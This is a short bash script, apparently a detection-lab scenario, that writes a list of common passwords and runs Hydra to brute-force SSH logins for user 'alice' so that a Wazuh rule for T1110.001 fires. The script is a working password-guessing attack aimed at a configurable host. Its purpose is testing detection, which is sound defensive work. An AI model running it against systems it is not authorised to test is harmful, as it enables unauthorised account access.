#!/bin/bash
# Scenario 1 — SSH brute force (triggers Wazuh rule 100001 → T1110.001)
# Hydra tries ~15 passwords against the target user 'alice'.
set -u
TARGET_HOST="${TARGET_HOST:-target}"
TARGET_PORT="${TARGET_PORT:-22}"
USER="${USER:-alice}"

cat > /tmp/passlist.txt <<'EOF'
123456
password
admin
root
alice
qwerty
letmein
welcome
monkey
iloveyou
football
dragon
baseball
master
shadow
EOF

echo "[*] Brute-forcing ${USER}@${TARGET_HOST}:${TARGET_PORT}"
hydra -l "${USER}" -P /tmp/passlist.txt -t 4 -I -V \
      ssh://"${TARGET_HOST}":"${TARGET_PORT}" || true
echo "[+] Done. Check Wazuh dashboard for rule 100001."
